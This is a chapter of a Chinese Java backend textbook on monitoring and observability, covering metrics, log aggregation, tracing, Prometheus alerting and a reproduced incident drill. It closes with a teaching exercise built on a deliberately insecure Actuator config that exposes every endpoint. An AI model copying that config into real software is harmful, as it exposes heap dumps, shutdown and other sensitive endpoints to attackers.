还有两个常被提到的方法：面向请求的服务看 **RED**（Rate 速率、Errors 错误、Duration 耗时），面向资源

（CPU、磁盘、连接池）看 **USE**（Utilization 使用率、Saturation 饱和度、Errors 错误）。它们与黄金信号 是同一种思路的不同说法。

**开发者思维** **饱和度为什么最值得早看**

延迟和错误是“症状”，用户已经受到影响了；饱和度是“前兆”。连接池的等待线程数从 0 变成 3， 接口可能还很快，可再过几分钟，排队的请求就会超时、报错。54.12 节的故障中， `hikaricp_connections_pending` 正是第一个出现异常的指标。所以告警以症状为主（直接反映用户体 验），饱和度指标作为补充，帮助你在用户感知之前介入。

### 54.7.2 HTTP 指标：http.server.requests

每个经过 Spring MVC 的请求都会被记录。它的标签：

| **标签** | **含义** |
| --- | --- |
| `method` 、 `status` | HTTP 方法与状态码 |
| `uri` | 路由模板，如 `/api/products/{id}` ；未匹配的请求为 `/**` |
| `outcome` | 状态码的类别： `SUCCESS` 、 `CLIENT_ERROR` 、 `SERVER_ERROR` 、 `REDIRECTION` 等 |

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

| **标签** | **含义** |
| --- | --- |
| exception | 没有被处理、抛出到框架之外的异常类名，否则为 none |
| error | Observation 记录到的错误，否则为 none |

### 注意 exception 标签：MiniMall 的业务异常都被 GlobalExceptionHandler 处理并转成了 404、409，所以 作者看到的所有序列都是 exception="none" 。统计错误率要看 status 或 outcome ，不要看 exception 。被 Spring Security 拒绝的请求同样会被记录，作者在管理端点与业务共用端口时看到过

### status="401",uri="/actuator/metrics" 的序列（使用独立管理端口后，管理端点的请求不计入这个指标，

### 54.3.5 节）。

### 默认只输出次数、总耗时和最大值。要计算分位数，需要开启直方图：

**YAML**

management: metrics:

 distribution: percentiles-histogram:

 http.server.requests: true _# 按名字前缀匹配_ _# slo:_

 _# http.server.requests: 100ms,300ms,1s_

### 按名字前缀匹配意味着 http.server.requests.active （正在处理中的请求）也会带上直方图，桶的数量需要

### 心中有数（54.5.7 节）。

## 54.7.3 JVM 指标

### 这些指标背后就是第 15 章用过的 MXBean。作者工程中的一段输出（真实输出，节选，省略了 application 标签）：

jvm\_memory\_used\_bytes{area="heap",id="G1 Eden Space"} 3.3554432E7 jvm\_memory\_used\_bytes{area="heap",id="G1 Old Gen"} 2.9633536E7

jvm\_memory\_max\_bytes{area="heap",id="G1 Eden Space"} -1.0 jvm\_memory\_max\_bytes{area="heap",id="G1 Old Gen"} 4.085252096E9

jvm\_memory\_usage\_after\_gc{area="heap",pool="long-lived"} 0.007253783929029774 jvm\_gc\_pause\_seconds\_count{action="end of minor GC",cause="G1 Evacuation Pause",

 gc="G1 Young Generation"} 3 jvm\_threads\_live\_threads 36.0

jvm\_threads\_states\_threads{state="blocked"} 0.0

- 堆使用量天然呈锯齿状：对象不断分配、GC 后回落，所以“堆用了 90%”本身说明不了问题。 **jvm\_memory\_usage\_after\_gc 是 GC 之后老年代的占用比例**，它持续升高才说明回收不掉——内存泄漏的 典型信号，适合做告警。
- 某些内存池的 max 是 -1（表示没有单独的上限），把它们直接相加会算错，求和前要过滤

### （ jvm\_memory\_max\_bytes \> 0 ）。

- jvm\_gc\_pause\_seconds 记录每次停顿， rate(...\_sum\[5m\]) 就是每秒有多少时间花在 GC 停顿上。
- jvm\_threads\_states\_threads{state="blocked"} 持续不为 0，结合第 16 章的线程转储排查锁竞争或死 锁。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 54.7.4 连接池指标：hikaricp.connections.\*

```
hikaricp_connections_active{pool="HikariPool-1"} 0.0hikaricp_connections_idle{pool="HikariPool-1"} 10.0
hikaricp_connections_pending{pool="HikariPool-1"} 0.0hikaricp_connections_max{pool="HikariPool-1"} 10.0
hikaricp_connections_timeout_total{pool="HikariPool-1"} 0.0
hikaricp_connections_usage_seconds_max{pool="HikariPool-1"} 0.083
```

这是空闲时的真实输出（节选，省略了 `application` 标签）。 `active` 是正被借出的连接数， `idle` 是空闲连 接数， `pending` **是正在排队等待连接的线程数**——第 24 章 24.8.4 节说的“线上监控等待获取连接的线程 数”指的就是它。 `timeout_total` 是等待超时、放弃的次数，一旦增长，用户就看到了报错。 `usage_seconds` 是每次借出连接后持有了多久：它变长，往往意味着事务里做了太多事，54.12 节的故障就是这样。

### 54.7.5 系统与进程指标

| **指标** | **用途** |
| --- | --- |
| `process_cpu_usage` / `system_cpu_usage` | 本进程 / 整台机器的 CPU 使用率（0～1） |
| `process_uptime_seconds` | 进程已运行多久，突然变小说明发生了重启 |
| `disk_free_bytes` | 磁盘剩余空间（日志写满磁盘是常见事故） |
| `logback_events_total{level="error"}` | 各级别日志的条数，ERROR 突增是很好的告警信号 |
| `application_ready_time_seconds` | 启动耗时，发布后对比 |

`system_load_average_1m` （系统负载）只在 Linux、macOS 上提供，作者的 Windows 环境中没有这个指 标。另外，JVM 指标看不到进程的常驻内存（RSS），也看不到容器的内存上限，第 15 章 15.11.1 节说过评 估内存要看“堆 + 非堆”，主机和容器层面的指标交给 node\_exporter、cAdvisor 等专门的采集器，同样由 Prometheus 抓取。

| **54.8 日志聚合与 traceId**  | **SHOULD KNOW** |
| --- | --- |
| **54.8.1 为什么需要集中式日志** |  |
| 一台服务器时， `ssh` 上去 `tail -f` 、 `grep` | （第 50 章）就够了。部署了 5 个实例，你要登录 5 台机器；跑在 |

容器里，容器一重建，里面的日志就没了；排查一次跨服务的问题，要在好几个系统之间来回比对时间。**日志** **聚合（Log Aggregation）** 把所有实例的日志实时采集到一个中心平台，统一检索、保存与告警。

**应用** **采集器** **存储与索引**

输出到标准输出或文件，JSON 格式 Filebeat、Grafana Alloy 等 Elasticsearch 或 Loki

**查询界面**

Kibana 或 Grafana

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 54.8.2 ELK 与 Loki

| **对比项** | **ELK** | **Loki** |
| --- | --- | --- |
| 组成 | Elasticsearch + Logstash + Kibana，常配合 Beats 采集 | Loki + 采集器（Grafana 推荐 Alloy）+ Grafana |
| 索引方式 | 对日志内容建立全文倒排索引 | 只索引少量标签，内容压缩存储 |
| 查询 | 任意字段全文检索，统计分析能力强 | 先按标签筛选，再在内容中过滤（LogQL） |
| 成本 | 存储与内存开销大 | 便宜得多，适合海量日志 |
| 适合 | 需要复杂检索与分析 | 已经使用 Prometheus 与 Grafana 的团队 |

国内云厂商也提供托管的日志服务（例如阿里云 SLS、腾讯云 CLS），原理相同。无论用哪一种，应用这一侧 的要求都一样：容器中输出到标准输出（第 51 章），使用第 36 章 36.9 节的结构化 JSON 日志，每行带上 traceId，敏感信息脱敏（第 36 章 36.7 节）。

### 54.8.3 用 traceId 把指标、日志和链路串起来

第 36 章的 `TraceIdFilter` 为每个请求生成 traceId，放进 MDC 并通过响应头返回。本章工程沿用了它（真

实输出）：

```
X-Trace-Id: 4f553c5fb1ff4f1c9606a5d59fe67be6
INFO ... [io-18054-exec-2] [demo-before-0002] c.example.minimall.service.OrderService :    order created, orderNo=20261102012503793899818, userId=1, totalAmount=459.00
```

第二行来自 54.11 节的演示：调用方在请求头中带上了 `X-Trace-Id: demo-before-0002` ，过滤器沿用了它。 排查时的路线就是 54.1.4 节的那张图：看板告诉你“21:00 起下单接口 5xx 增多”；到日志平台筛选这一时 段、这个接口的 ERROR，拿到一个 traceId；再用 traceId 查出这次请求的全部日志，在微服务中还能查到 它的完整链路。在日志平台中按字段查询，例如 Loki 的 LogQL `{app="minimall"} | json |` `traceId="4f553c5f..."` 、Kibana 的 `traceId: "4f553c5f..."` （示例）。

**最佳实践** **让日志平台真正好用**

1. 一律输出结构化 JSON，固定字段：时间（UTC）、级别、应用名、实例、traceId、Logger、消

息、错误码。

2. 用户报错时能拿到 traceId：响应头返回它，前端在错误提示中显示。
3. 采集、存储都会花钱：成功的高频请求不必逐条记录，用指标统计；日志按重要性设置不同的保存期 限。
4. ERROR 级别只留给“需要有人处理”的事件，否则基于 ERROR 数量的告警会变成噪音。

### 54.9 分布式追踪简介 ADVANCED

一次下单在微服务中可能经过网关、订单服务、库存服务、支付服务，任何一段都可能慢。**分布式追踪** **（Distributed Tracing）** 把一次请求的完整路径记录成一棵树：

**Trace（链路）**：一次请求的全过程，由 traceId 标识。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

- **Span（跨度）**：链路中的一段操作，例如“订单服务处理 POST /api/orders”“执行一条 SQL”“调用 库存服务”，记录开始时间、耗时、标签和父 Span 的 id。
- **上下文传播（Context Propagation）**：调用下游时，通过请求头把 traceId 和当前 spanId 传过去。 W3C Trace Context 标准的请求头是 `traceparent` ，格式为 ` 00-<32  `位十六进制`  traceId>-<16  `位十六进 制父`  spanId>-<2  `位标志\> （第 26 章提到过它）。
- **采样（Sampling）**：全量记录成本太高，通常只记录一部分链路。

Trace：POST /api/orders，共 320 ms

Span：网关转发 320 ms

Span：订单服务 300 ms

Span：查询商品 SQL 8 ms Span：调用库存服务 40 ms Span：调用短信服务 230 ms

上图是示意：从这样一棵树上，一眼就能看出时间花在了短信调用上。 Spring Boot 3 使用 **Micrometer Tracing**（取代了 Spring Boot 2 的 Spring Cloud Sleuth），它是追踪的 门面，需要一个**桥接**（OpenTelemetry 或 Brave）和一个**导出器**（把 Span 发送到 Zipkin，或通过 OTLP 发 送到 OpenTelemetry Collector，再转到 Jaeger、Tempo 等）：

**XML**

```
<dependency>
  <groupId>io.micrometer</groupId>
  <artifactId>micrometer-tracing-bridge-otel</artifactId></dependency>
```

` <!--  `_导出到_`  Zipkin  `_时再加：_`io.opentelemetry:opentelemetry-exporter-zipkin -->`

**YAML**

```
management:  tracing:
```

 `sampling:` `probability:` `1.0` _# 默认_`  0.1 `_；开发环境全采样，生产环境按流量调低_

```
  # zipkin:
  #   tracing:
  #     endpoint: http://localhost:9411/api/v2/spans
```

作者在本章工程的一个副本中只加入了桥接（去掉了第 36 章的 `TraceIdFilter` ，没有配置导出器），默认日 志格式中立即出现了 `[traceId-spanId]` 。第二个请求在请求头中带上了 `traceparent: 00-` `4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01` （真实输出，节选）：

```
INFO ... [io-18054-exec-5] [74c11096657e8f773a99b110bf438f69-38d0384c2b2fba5c]
    c.example.minimall.service.OrderService : order created, ..., totalAmount=129.00
```

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性 `INFO ... [io-18054-exec-9] [4bf92f3577b34da6a3ce929d0e0e4736-661084e64b1cb475]`

```
    c.example.minimall.service.OrderService : order created, ..., totalAmount=129.00
```

第一个请求没有上游，生成了新的 traceId；第二个请求沿用了上游的 traceId `4bf92f35...` ，并生成了自己 的 spanId。HTTP 客户端（使用自动配置的 `RestClient.Builder` 时）会自动把 `traceparent` 传给下游。这 套机制在第 58 章的微服务中真正发挥作用；默认不会把 traceId 写进响应头，如果仍想像第 36 章那样返回 给调用方，可以写一个过滤器从当前 Span 中取出 traceId。

**版本说明** **追踪的演进** Spring Boot 2.x 用 Spring Cloud Sleuth；Spring Boot 3.0 起改为 Micrometer Tracing，配置前缀 为 `management.tracing.*` ，Sleuth 不再支持 Boot 3。附录 D 的实测没有覆盖 Spring Boot 4 中的追踪 配置，升级时请以官方迁移指南为准。另一种选择是 OpenTelemetry 官方的 Java Agent：以 - `javaagent` 方式启动，无需修改代码即可自动埋点，适合不方便改代码的老系统。

### 54.10 告警与 SLO SHOULD KNOW

看板需要有人盯着，**告警（Alerting）** 则在你不看的时候主动找你。好的告警让人在用户投诉之前就开始处 理；糟糕的告警让人半夜被吵醒，却发现什么都不用做。

### 54.10.1 SLI、SLO 与错误预算

- **SLI（Service Level Indicator，服务水平指标）**：一个可测量的量，例如“下单接口在 300 毫秒内成功 返回的请求比例”。54.6.4 节第 5 个查询算的就是它。
- **SLO（Service Level Objective，服务水平目标）**：对 SLI 的目标，例如“30 天内达到 99.9%”。
- **SLA（Service Level Agreement，服务水平协议）**：写进合同、达不到要赔偿的承诺，通常比内部 SLO 宽松。
- **错误预算（Error Budget）**：1 − SLO。99.9% 意味着 30 天内允许 0.1% 的请求失败，折算成全站不可 用时间，约为 30 × 24 × 60 × 0.001 = 43.2 分钟。

错误预算把“稳定”与“迭代速度”变成了可以量化的权衡：预算充足时可以大胆发布；预算快用完时，暂停 有风险的变更，优先修稳定性问题。它也回答了“要不要追求 100% 可用”——不要，100% 意味着永远不 能发布任何变更。

### 54.10.2 告警规则

最简单的是 **阈值告警**：“5xx 错误率超过 1% 并持续 5 分钟”。更进一步的是基于 SLO 的 **燃烧率（Burn** **Rate）告警** **ADVANCED** ：例如“过去 1 小时的错误率超过 14.4 × 0.1% = 1.44%”，表示按这个速度，一 个月的错误预算两天多就会耗尽（1 小时消耗了 14.4 / 720 = 2% 的预算），必须马上处理；同时检查一个短 窗口（如 5 分钟），确认问题仍在持续，减少误报。

Prometheus 的告警规则写在单独的文件中（示例，完整的 6 条规则见配套源码 `monitoring/prometheus/alert-rules.yml` ）：

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**monitoring/prometheus/alert-rules.yml（示例，节选）** **YAML**

groups: - name: minimall-availability

 rules: - alert: MiniMallInstanceDown

 expr: up{job="minimall"} == 0 for: 1m

 labels: severity: critical

 annotations: summary: "MiniMall 实例 {{ $labels.instance }} 无法抓取"

 - alert: MiniMallHighErrorRate expr: \|

 sum by (instance) (rate(http\_server\_requests\_seconds\_count{ application="minimall", uri=~"/api/.\*", status=~"5.."}\[5m\]))

 / sum by (instance) (rate(http\_server\_requests\_seconds\_count{

 application="minimall", uri=~"/api/.\*"}\[5m\])) \> 0.01

 for: 5m labels:

 severity: critical annotations:

 summary: "{{ $labels.instance }} 的 5xx 错误率超过 1%" description: "最近 5 分钟 5xx 占比 {{ $value \| humanizePercentage }}。"

 - name: minimall-saturation rules:

 - alert: MiniMallDbPoolPending expr: \|

 max by (instance) (hikaricp\_connections\_pending{application="minimall"}) \> 0 for: 5m

 labels: severity: warning

 annotations: summary: "{{ $labels.instance }} 持续有线程在等待数据库连接"

- expr 的结果非空时条件成立； **for 要求条件持续成立一段时间**才真正触发，过滤掉一瞬间的抖动。
- labels.severity 决定告警的级别和通知方式， annotations 是给人看的说明，可以引用标签和当前值。
- 另外几条规则：P99 超过 1 秒、GC 后老年代占用超过 80%、10 分钟内库存不足失败超过 50 次（业务 告警，通知运营而不是开发）。
- 消息队列的积压与死信（第 47 章）不在应用的 /actuator/prometheus 中，而是由 RabbitMQ 自带的 rabbitmq\_prometheus 插件在 15692 端口提供，给 Prometheus 再加一个抓取任务即可。它的 /metrics 默认只输出整个节点的汇总值，按队列告警要抓取 /metrics/per-object ，之后可以写出这样 的规则（示例）： rabbitmq\_queue\_messages\_ready{queue="minimall.points.queue"} \> 1000 并持续 10 分钟（消费跟不上，消息在积压）； rabbitmq\_queue\_messages\_ready{queue=~".\*dlq"} \> 0 （死信队列里 有消息，需要有人处理）。本书的验证环境没有启用这个插件，指标名与标签按 RabbitMQ 4.1 的官方文 档和插件文件核对，没有实际抓取。

### Prometheus 只负责判断“是否告警”，通知交给 Alertmanager：

**monitoring/alertmanager/alertmanager.yml（示例）** **YAML**

route: receiver: ops-webhook

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

 `group_by:` \[`alertname`, `instance`\] `group_wait:` `30s` _# 第一条告警到达后等_`  30  `_秒，把同组的告警合并发送_

 `group_interval:` `5m` `repeat_interval:` `4h` _# 问题未恢复时，每_`  4  `_小时提醒一次_

```
  routes:
    - matchers:
        - severity="critical"      receiver: ops-webhook
      repeat_interval: 1h
receivers:
  - name: ops-webhook
```

 `webhook_configs:` - `url:` `http://host.docker.internal:5001/alerts` _# 换成企业微信、钉钉等的转发服务_ `send_resolved:` `true`

`inhibit_rules:` _# 实例已经宕机时，不再重复发送这个实例的_`  warning  `_告警_

```
  - source_matchers:
      - alertname="MiniMallInstanceDown"
    target_matchers:
      - severity="warning"
    equal: [instance]
```

**分组**把同一时间、同一原因的几十条告警合并成一条消息；**抑制（inhibit）**让“实例宕机”出现时，同一实

例上的其他告警不再发送；**静默（silence）**用于计划内的维护窗口，在 Alertmanager 的界面上设置。

### 54.10.3 告警分级与告警疲劳

| **级别** | **例子** | **通知方式** | **响应要求** |
| --- | --- | --- | --- |
| P0（critical） | 全站不可用、下单失败率超过 5% | 电话 + 即时消息 | 几分钟内 |
| P1（critical） | 5xx 超过 1%、P99 超过 1 秒持续 10 分钟 | 即时消息并 @值班人 | 30 分钟内 |
| P2（warning） | 连接池持续等待、老年代占用高、磁盘使用 80% | 团队群 | 工作时间处理 |
| P3（info） | 证书 30 天后到期、发布完成 | 看板或日报 | 排进计划 |

**常见错误** **什么都告警**

**错误写法**：每条 ERROR 日志都发一条消息；CPU 超过 80% 立即告警；没有 `for` ，指标稍一抖动就通

知。

**后果**：值班群一天几百条消息，大多数不需要任何处理。人们很快学会忽略告警——**告警疲劳（Alert** **Fatigue）**——真正的故障就淹没在噪音里。

**正确写法**：只对“需要有人立即行动”的事告警，优先针对用户能感受到的**症状**（错误率、延迟、可用 性），而不是每一个可能的**原因**；原因类指标放进看板。每条告警都要有负责人和处理手册 （Runbook）链接；定期回顾，连续几周没人处理的告警要么修改阈值，要么删掉。

### 54.11 运行时调整：/actuator/loggers SHOULD KNOW

第 36 章 36.5.5 节已经介绍过这个端点。线上排查时最常见的用法是：**临时把某个包调到 DEBUG，收集到需** **要的日志后立即改回**。作者在本章工程中完整走了一遍（真实输出；使用运维账号，日志行省略了时间戳等前

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 缀）：

GET /actuator/loggers/com.example.minimall.service -\> 200 {"effectiveLevel":"INFO"} GET /api/products/15 与 POST /api/orders 之后，日志中只有一行：

 \[demo-before-0002\] c.example.minimall.service.OrderService : order created, ...

POST /actuator/loggers/com.example.minimall.service {"configuredLevel":"DEBUG"} -\> 204 POST /actuator/loggers/com.example.minimall.mapper {"configuredLevel":"DEBUG"} -\> 204 GET /actuator/loggers/com.example.minimall.service

 -\> 200 {"configuredLevel":"DEBUG","effectiveLevel":"DEBUG"}

### 再发同样两个请求，日志立刻详细起来（节选）：

DEBUG \[demo-after-0001\] c.e.minimall.service.ProductService : query product, id=15 DEBUG \[demo-after-0001\] c.e.m.mapper.ProductMapper.findById : ==\> Preparing: SELECT id, category\_id, name, price, stock, status FROM products WHERE id = ?

DEBUG \[demo-after-0001\] c.e.m.mapper.ProductMapper.findById : ==\> Parameters: 15(Long) DEBUG \[demo-after-0001\] c.e.m.mapper.ProductMapper.findById : \<== Total: 1 DEBUG \[demo-after-0002\] c.e.m.m.ProductMapper.decreaseStock : ==\> Parameters: 1(Integer), 15(Long), 1(Integer)

DEBUG \[demo-after-0002\] c.e.m.m.ProductMapper.decreaseStock : \<== Updates: 1 INFO \[demo-after-0002\] c.example.minimall.service.OrderService : order created, ...

### MyBatis 的 SQL 日志打在 Mapper 接口全名对应的 Logger 上（第 33 章），所以调整

### com.example.minimall.mapper 就能在不重启的情况下看到每条 SQL 和参数。最后用 {"configuredLevel":null} 恢复， GET 又回到 {"effectiveLevel":"INFO"} ，再请求一次，新增的日志行数 为 0。在此期间， logback\_events\_total{level="debug"} 从 0 增加到了 17。

### 使用时要记住：修改只存在于内存中，重启即失效；多实例部署时每个实例都要改； null 表示恢复继承，而 不是“回到配置文件中的值”；把 ROOT 调成 DEBUG 会让框架的日志瞬间淹没磁盘，绝对不要这样做；这个 端点必须只对运维开放（54.3.5 节），要求更严格的环境可以设成 access: read-only 。

### 调试训练 密码正确，修改日志级别却得到 403

### 现象（Symptom）： GET /actuator/loggers/... 正常，带着正确的运维账号 POST 修改级别，返回

### 403。

### 错误信息（Error Message）（真实输出，节选）：

HTTP/1.1 403 {"timestamp":"2026-11-02T01:32:56.858+00:00","status":403,"error":"Forbidden", "path":"/actuator/loggers/com.example.minimall.service"}

**可能原因（Possible Causes）**：1. 账号没有 ADMIN 角色；2. CSRF 防护拦截了没有令牌的 POST；3.

### 端点的访问级别是 read-only （这时是 405，而不是 403）。

### 排查过程（Investigation）：1. 同一个账号 GET 成功，说明认证和角色都没有问题，问题只出在 “写”操作上。2. 既然 POST 改不了级别，就用启动参数 -- logging.level.org.springframework.security=DEBUG 临时重启一个实例，再请求一次：

o.s.security.web.FilterChainProxy : Securing POST /actuator/loggers/com.example.minimall.service

o.s.security.web.csrf.CsrfFilter : Invalid CSRF token found for http://127.0.0.1:18054/actuator/loggers/com.example.minimall.service

o.s.s.w.access.AccessDeniedHandlerImpl : Responding with 403 status code

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**根本原因（Root Cause）**：管理端点的过滤器链没有关闭 CSRF。CSRF 防护是为浏览器的 Cookie 会 话设计的（第 43 章），用 Basic 认证调用的工具接口不需要它，却会因为拿不到令牌被拦截。 **修复（Fix）**：在管理端点的那条链上加 `.csrf(AbstractHttpConfigurer::disable)` ，并保持无状态会话 （54.3.5 节的 `SecurityConfig` ）。

**预防（Prevention）**：为管理端点的写操作写一个集成测试（ `POST` 返回 204）；关闭 CSRF 的范围只

限于确实不使用 Cookie 会话的那条链。

### 54.12 线上问题排查流程 MUST KNOW

### 54.12.1 七个步骤

**告警**

指标越过阈值，值班人收到通知

打开看板

**看指标定范围**

哪个接口、哪些实例、从何时开始，是否与发布或流量变化同时发生

用户正在受影响，先恢复服务

**止血**

回滚、降级、扩容、限流；动手前先保留现场

按圈定的时间窗与接口追查

**查日志与链路**

按错误码、traceId 找到具体的失败请求与慢请求

形成假设并验证

**定位根因**

线程转储、SQL 与锁等待、配置差异

**修复**

改代码、补测试、正常发布

**复盘**

时间线、根因、影响面、改进项

**开发者思维** **先止血，再追根因**

线上故障的第一目标是**恢复服务**，而不是搞清楚原因。如果故障恰好在一次发布之后开始，最快的止血 手段就是回滚，哪怕你还不知道新版本错在哪里；回滚之后，再从容地分析保留下来的日志、指标和线 程转储。反过来，一边让用户持续失败、一边在线上调试代码，是最糟糕的做法。止血手段要提前准备 好：可以一键回滚的发布流程（第 52、53 章）、可以随时关闭的功能开关、可以快速扩容的部署方 式。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

## 54.12.2 演练：一次真实复现的“下单变慢”

### 54.1.1 节的故障，作者在本章工程的一个副本中真实复现了一遍。假设 1.4.0 版本加了一个需求“下单成功后 发短信”，开发者把调用直接写在了下单事务里：

**OrderService.doCreateOrder（1.4.0 版本，节选，错误示范）** **Java**

orderMapper.insert(order); _// ... 保存订单明细_

smsClient.post().uri("/sms/send").retrieve().toBodilessEntity(); _// 在事务里同步调用外部接口_ log.info("order created, orderNo={}, userId={}, totalAmount={}", ...);

### 模拟的短信服务每次需要 1.5 秒。为了在笔记本上几秒内复现，作者把连接池缩小为 3、获取连接的超时缩短 为 2 秒（ spring.datasource.hikari.maximum-pool-size=3 、 connection-timeout=2000 ），然后同时发起 12 个下单请求。

### 第 1 步，告警。12 个请求中 4 个成功，耗时依次为 1.54、3.00、4.44、5.87 秒；8 个在 2.0 秒左右返回

### 500。错误率和 P99 两条告警（54.10.2 节）都会被触发。

### 第 2 步，看指标。在请求进行中抓取 /actuator/prometheus （真实输出，省略标签）：

hikaricp\_connections\_active 3.0 hikaricp\_connections\_pending 9.0

minimall\_orders\_inflight 12.0

### 3 个连接全被占用，9 个线程在排队，12 个下单请求同时在途——饱和度指标直接指向了数据库连接池。两 轮压测之后， hikaricp\_connections\_timeout\_total 为 16，

### minimall\_orders\_failed\_total{reason="INTERNAL\_ERROR"} 也是 16，成功下单的平均耗时为 3.49 秒（ \_sum

### 31.4269129 / \_count 9；9 单中 8 单来自两轮压测，另 1 单是单独发出的请求）。

**第 3 步，止血**。按演练的设定，出问题的只有下单接口，而且是 1.4.0 发布之后才开始的。这时还不知道新版 本错在哪里，也不必等查清：回滚到上一个版本，或者用功能开关关掉 1.4.0 新加的短信功能。动手之前先花 一两分钟保留现场（第 61 章 61.5.1 节）：趁故障还在发生，通过 /actuator/threaddump 抓取线程转储（间 隔几秒抓两三次），在数据库里查一次锁等待——回滚之后，这些现场就没有了；日志和指标本来就会保存 下来。也不要看到连接池耗尽就急着“把连接池调大”：连接被谁占着还不知道，如果瓶颈在别处（第 5 步 会看到，正是外部调用和行锁），池子越大，排队等锁的事务越多，数据库压力反而更大。 **第 4 步，查日志**。按第 2 步圈定的时间窗筛选 ERROR，看到的是同一种异常：

ERROR \[c137f19c4a6b4368b86ebc75dfa9e8c5\] c.e.m.exception.GlobalExceptionHandler : unexpected error, path=/api/orders

org.springframework.transaction.CannotCreateTransactionException: Could not open JDBC Connection for transaction

Caused by: java.sql.SQLTransientConnectionException: HikariPool-1 - Connection is not available, request timed out after 2003ms (total=3, active=3, idle=0, waiting=7)

### 第 5 步，定位根因。连接都去哪了？看第 3 步在请求进行中抓取的线程转储（节选）：

"http-nio-18054-exec-1" ... TIMED\_WAITING at com.zaxxer.hikari.pool.HikariPool.getConnection(HikariPool.java:160)

 at ...DataSourceTransactionManager.doBegin(DataSourceTransactionManager.java:271) at ...TransactionTemplate.execute(TransactionTemplate.java:137)

 at com.example.minimall.service.OrderService.createOrder(OrderService.java:57) "http-nio-18054-exec-5" ... WAITING

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性 at ...JdkClientHttpRequest.executeInternal(JdkClientHttpRequest.java:113)

 at ...DefaultRestClient$DefaultResponseSpec.toBodilessEntity(DefaultRestClient.java:799) at com.example.minimall.service.OrderService.doCreateOrder(OrderService.java:104)

 at ...TransactionTemplate.execute(TransactionTemplate.java:140)

大多数线程在等连接；拿到连接的线程停在第 104 行——事务里的短信调用。还有一个疑点：3 个连接本可 以并行处理 3 单，为什么成功的 4 单恰好每隔 1.5 秒完成一单？再看第 3 步在数据库里查到的锁等待（第 23 章；真实输出，节选， waiting\_query 本来就被 sys 库截断过，为了排版又截短了一些）：

mysql\> SELECT locked\_table, locked\_type, waiting\_query, blocking\_pid, blocking\_query -\> FROM sys.innodb\_lock\_waits;

locked\_table locked\_type waiting\_query blocking\_pid blocking\_query \`book\_ch54\`.\`products\` RECORD UPDATE products SET stock = st ... 1158 NULL mysql\> SELECT id, command, time, state, info FROM information\_schema.processlist

 -\> WHERE db='book\_ch54' ORDER BY id; 1157 Query 0 updating UPDATE products SET stock = stock - 1, version = version + 1 ... 1158 Sleep 0 NULL

1159 Query 0 updating UPDATE products SET stock = stock - 1, version = version + 1 ...

持有 products 中 id=16 这一行锁的连接 1158 处于 Sleep 状态， blocking\_query 为 NULL：它的事务**没** **有在执行任何 SQL**，而是在等应用那边的短信接口。所有订单都买了同一件商品，扣库存的 UPDATE 只能一 个接一个地等这把行锁。

根因清楚了：**在数据库事务中同步调用外部接口**，让每个事务把连接和行锁多占了 1.5 秒，连接池被耗尽，后 来的请求等不到连接而超时。这正是第 39 章反复强调的“事务里不要做远程调用”。

**第 6 步，修复**。把短信移出事务：事务提交后再发送，用第 39 章的 @TransactionalEventListener(phase = AFTER\_COMMIT) ，或者投递一条消息异步处理（第 47、57 章）；调用外部接口一律设置超时（第 57 章）， 必要时加熔断（第 58 章）。

**第 7 步，复盘**。写下时间线（何时发布、何时告警、何时止血、何时恢复）、根因、影响的订单数（从数据 库统计，而不是从指标估算），以及改进项：为 hikaricp\_connections\_pending 配置告警；代码评审清单加 入“事务中禁止远程调用”；发布前对下单接口做并发压测（第 59 章）。复盘的目的是改进系统，而不是追 究个人。

**面试提示** **怎样回答“线上接口变慢，你怎么排查”** 不要一上来就说“看日志”。按本节的顺序回答：先说如何发现（告警或用户反馈），再说如何用指标 定范围（哪个接口、哪些实例、何时开始、和发布是否相关），接着一定要提到止血（保留现场后先回 滚，不等查清原因），然后是日志与链路、线程转储、数据库的慢查询与锁等待，最后是修复和复盘。 能结合一次真实经历或本节这样的演练，并说出 hikaricp\_connections\_pending 、P99 这样具体的指 标，会非常加分。

**阶段验收** **Phase 8 到此结束** 学完本章，第四卷“可交付、可运维”的部分就完整了：测试保护代码（第 48、49 章），Linux 与 Docker 运行代码（第 50、51 章），部署与 CI/CD 交付代码（第 52、53 章），监控让你知道它是否 在正常工作。请完成 Phase 8 阶段验收，其中任务 3 要求为项目配置端点暴露、健康组与自定义指标。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 54.13 本章练习

### 一、概念题

**练习 54-1**　指标、日志、链路追踪分别回答什么问题？为什么“统计过去一小时库存不足的次数”应该用 指标而不是数日志？举一个只有指标、无法定位问题的例子。

**练习 54-2**　下面五种情况，应该让存活检查失败、让就绪检查失败，还是两者都不影响？说明理由。（1） 应用发生死锁，所有请求都卡住；（2）应用刚启动，正在预热缓存；（3）MySQL 宕机；（4）Redis 宕 机，但缓存有降级方案；（5）应用收到 SIGTERM，正在优雅停机。

**练习 54-3**　`management.endpoints.web.exposure` 、 `management.endpoint.<id>.access` 、Spring Security 规则、 `management.server.port` 各自解决什么问题？只做其中一项，能保证管理端点的安全吗？ **练习 54-4**　为下面每个需求选择 Counter、Gauge、Timer 或 DistributionSummary，并说明理由： （1）发送短信的次数；（2）当前 WebSocket 连接数；（3）调用支付接口的耗时；（4）每次上传图片的 字节数；（5）RabbitMQ 队列中积压的消息数。

**练习 54-5**　为什么描述接口延迟要用 P99 而不是平均值？为什么直方图可以跨实例聚合，而应用内用 `publishPercentiles` 算好的百分位不行？

### 二、代码阅读题

**练习 54-6**　阅读下面的配置（Spring Boot 3.5，项目引入了 Spring Security 并自定义了过滤器链，管理 端点都要求 `ADMIN` 角色），回答：（1）哪些端点通过 HTTP 暴露？ `heapdump` 、 `shutdown` 呢？（2）匿名访 问 `/actuator/health` 能看到什么？（3）这份配置放到生产环境有什么问题？

**YAML**

```
management:  endpoints:
    web:
      exposure:
        include: "*"
